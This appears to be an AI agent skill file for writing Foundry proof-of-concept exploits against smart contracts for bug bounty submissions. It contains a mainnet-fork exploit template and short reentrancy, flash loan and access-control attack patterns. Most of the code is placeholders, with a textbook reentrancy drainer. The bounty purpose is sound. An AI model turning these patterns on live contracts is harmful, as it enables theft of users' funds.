---
name: poc-generator
description: Generate executable Foundry proof-of-concept exploits for smart contract vulnerabilities. Use after identifying a vulnerability to create a working PoC for bounty submission.

---

# PoC Generator

## PoC Requirements (Immunefi Standard)
A valid PoC MUST:
1. **Compile and run** with `forge test --match-test test_<name> -vvv`
2. **Fork mainnet** at a specific block (reproducible)
3. **Start from a realistic state** (no unrealistic `deal()` or `vm.store()` unless justified)
4. **Demonstrate concrete impact** (stolen funds, locked tokens, broken invariant)
5. **Include clear comments** explaining each step
6. **Assert the exploit outcome** (not just "it didn't revert")

## Standard PoC Template

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

interface ITarget {
    function vulnerableFunction(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
}

contract PoCExploit is Test {
    // Constants
    address constant TARGET = 0x0000000000000000000000000000000000000001; // Replace
    address constant TOKEN = 0x0000000000000000000000000000000000000002;  // Replace
    uint256 constant FORK_BLOCK = 12345678; // Block BEFORE any patch

    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    ITarget target;
    IERC20 token;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL"), FORK_BLOCK);
        target = ITarget(TARGET);
        token = IERC20(TOKEN);
        deal(address(token), attacker, 1000e18);
    }

    function test_exploit_description() public {
        uint256 attackerBalanceBefore = token.balanceOf(attacker);
        uint256 targetBalanceBefore = token.balanceOf(address(target));

        console.log("=== Initial State ===");
        console.log("Attacker balance:", attackerBalanceBefore);
        console.log("Target balance:", targetBalanceBefore);

        // Step 1: [Describe action]
        vm.startPrank(attacker);
        // ... exploit steps ...
        vm.stopPrank();

        // Verify Impact
        uint256 attackerBalanceAfter = token.balanceOf(attacker);
        uint256 targetBalanceAfter = token.balanceOf(address(target));

        console.log("=== Final State ===");
        console.log("Attacker balance:", attackerBalanceAfter);
        console.log("Target balance:", targetBalanceAfter);
        console.log("Attacker profit:", attackerBalanceAfter - attackerBalanceBefore);

        assertGt(attackerBalanceAfter, attackerBalanceBefore, "Attacker should profit");
        assertLt(targetBalanceAfter, targetBalanceBefore, "Target should lose funds");
    }
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
```

## Running the PoC

```bash
forge test --match-test test_exploit -vvv --fork-url $ETH_RPC_URL
forge test --match-test test_exploit -vvv --gas-report
forge test --match-test test_exploit -vvv --fork-block-number 12345678
```

## PoC Patterns by Vulnerability Type

### Flash Loan PoC
```solidity
contract FlashLoanPoC is Test, IFlashLoanReceiver {
    function test_flashLoanExploit() public {
        vm.startPrank(attacker);
        flashLender.flashLoan(address(this), token, amount, "");
        vm.stopPrank();
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        // 1. Manipulate  2. Extract  3. Repay
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}
```

### Reentrancy PoC
```solidity
contract ReentrancyPoC is Test {
    AttackerContract attackerContract;

    function setUp() public {
        attackerContract = new AttackerContract(address(target));
    }

    function test_reentrancyExploit() public {
        vm.deal(address(attackerContract), 1 ether);
        attackerContract.attack();
        assertGt(address(attackerContract).balance, 1 ether);
    }
}

contract AttackerContract {
    ITarget target;
    uint256 count;

    constructor(address _target) { target = ITarget(_target); }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (count++ < 5 && address(target).balance >= 1 ether) {
            target.withdraw();
        }
    }
}
```

### Governance/Access Control PoC
```solidity
function test_accessControlBypass() public {
    assertFalse(target.hasRole(ADMIN_ROLE, attacker));
    vm.startPrank(attacker);
    target.adminOnlyFunction(maliciousData);
    vm.stopPrank();
    assertEq(target.criticalState(), maliciousData);
}
```

## Checklist Before Submission
- [ ] PoC compiles: `forge build`
- [ ] PoC runs and passes: `forge test --match-test test_exploit -vvv`
- [ ] Fork block is specified and justified
- [ ] All addresses are real mainnet addresses
- [ ] Impact is clearly asserted (not just "no revert")
- [ ] Console output shows dollar amounts
- [ ] Comments explain every step
- [ ] Remediation code is included (optional but recommended)
